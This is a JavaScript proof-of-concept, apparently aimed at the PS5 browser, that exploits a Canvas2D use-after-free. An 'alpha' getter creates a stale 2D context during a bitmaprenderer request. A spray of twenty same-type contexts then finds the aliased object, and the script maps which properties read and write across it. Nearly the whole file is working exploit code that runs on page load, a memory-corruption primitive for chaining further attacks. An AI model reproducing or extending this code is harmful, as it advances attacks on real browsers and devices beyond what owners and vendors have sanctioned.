// p175: Canvas2D same-type alias - trigger B (alpha getter + bitmaprenderer).
// Proven on 14.10 (probe line V8462-V8468): the stale victim context and the
// 20-context same-type spray read/write each other's values bidirectionally
// across 16/16 tested channels. The alias index is dynamic per run (0, 5, 6,
// 15 observed) - discover it at runtime, never hardcode it.
// Scope: heap overlap between two CanvasRenderingContext2D wrappers. This is
// NOT kernel R/W and NOT a sandbox escape. Numeric channels reject
// pointer-shaped doubles; string channels are the pointer-bearing ones.
// Stop at the first bidirectional proof - extra rounds after success OOM the
// WebProcess.
// Run as a standalone script in the PS5 guide browser or via fuzz.html.
(function () {
  var PREFIX = 'P175-CANVAS-ALIAS-';
  var retained = window.__p175Images || [];
  window.__p175Images = retained;

  function emit(message) {
    var record = PREFIX + message;
    if (typeof window.log === 'function') {
      window.log(record);
      return;
    }
    try {
      var image = new Image();
      image.src = '/beacon?m=' + encodeURIComponent(record);
      retained.push(image);
    } catch (e) {
      // The on-screen record remains available if the beacon endpoint is absent.
    }
    var line = document.createElement('div');
    line.textContent = record;
    document.body.appendChild(line);
  }

  function beacon(name, value) {
    emit(name + ' ' + value);
  }

  var logger = {
    ok: function (m) {
      emit('OK ' + m);
    },
    warn: function (m) {
      emit('WARN ' + m);
    },
  };

  async function run() {
    var ROUNDS = 3;
    var SPRAY = 20;
    for (var round = 1; round <= ROUNDS; round++) {
      var victim = null;
      var alphaCalls = 0;
      var canvas = document.createElement('canvas');
      var settings = {};
      Object.defineProperty(settings, 'alpha', {
        get: function () {
          alphaCalls++;
          if (alphaCalls === 1) victim = canvas.getContext('2d');
          return true;
        },
      });
      canvas.getContext('bitmaprenderer', settings);
      if (!victim) {
        beacon('CANVAS_ALIAS', 'round=' + round + '|no-victim');
        continue;
      }
      var spray = [];
      for (var j = 0; j < SPRAY; j++) {
        var cc = document.createElement('canvas');
        var ctx = cc.getContext('2d');
        if (ctx) {
          ctx.lineWidth = 100 + j;
          spray.push(ctx);
        }
      }
      var lw = victim.lineWidth;
      var idx = Math.round(lw - 100);
      var bi = 0;
      if (idx >= 0 && idx < spray.length) {
        victim.lineWidth = 999;
        if (spray[idx].lineWidth === 999) {
          spray[idx].lineWidth = 555;
          if (victim.lineWidth === 555) bi = 1;
        }
      }
      if (!bi) {
        logger.warn('CANVAS ALIAS round=' + round + ' lw=' + lw + ' idx=' + idx + ' bi=0');
        beacon('CANVAS_ALIAS', 'round=' + round + '|lw=' + lw + '|idx=' + idx + '|bi=0');
        for (var k = 0; k < 50; k++) new ArrayBuffer(1024);
        continue;
      }
      logger.ok('CANVAS ALIAS idx=' + idx + ' bidirectional=1');
      beacon('CANVAS_ALIAS', 'round=' + round + '|lw=' + lw + '|idx=' + idx + '|bi=1');
      // Channel map through the alias: which properties carry bidirectionally?
      var channels = [
        ['lineWidth', 7.5, 9.5],
        ['globalAlpha', 0.25, 0.75],
        ['miterLimit', 3.5, 4.5],
        ['shadowBlur', 5, 6],
        ['lineDashOffset', 2.5, 3.5],
        ['shadowOffsetX', 4, 5],
        ['shadowOffsetY', 6, 7],
        ['fillStyle', '#ff0000', '#00ff00'],
        ['strokeStyle', '#0000ff', '#ffff00'],
        ['lineCap', 'round', 'square'],
        ['lineJoin', 'round', 'bevel'],
        ['globalCompositeOperation', 'copy', 'xor'],
        ['font', '11px serif', '12px sans-serif'],
        ['textAlign', 'center', 'right'],
        ['textBaseline', 'middle', 'top'],
        ['direction', 'rtl', 'ltr'],
      ];
      var carried = [];
      for (var ci = 0; ci < channels.length; ci++) {
        var cname = channels[ci][0];
        var ca = channels[ci][1];
        var cb = channels[ci][2];
        var fwd = 0;
        var rev = 0;
        try {
          victim[cname] = ca;
          fwd = spray[idx][cname] === ca ? 1 : 0;
          if (fwd) {
            spray[idx][cname] = cb;
            rev = victim[cname] === cb ? 1 : 0;
          }
        } catch (ce) {}
        if (fwd && rev) carried.push(cname);
        beacon('CANVAS_CHANNEL', cname + '|fwd=' + fwd + '|rev=' + rev);
      }
      logger.ok('CANVAS CHANNELS ' + (carried.join(',') || 'none'));
      beacon('CANVAS_CHANNELS', carried.join(',') || 'none');
      return; // one bidirectional alias is the proof - stop before OOM
    }
  }

  window.addEventListener('load', function () {
    run();
  });
})();
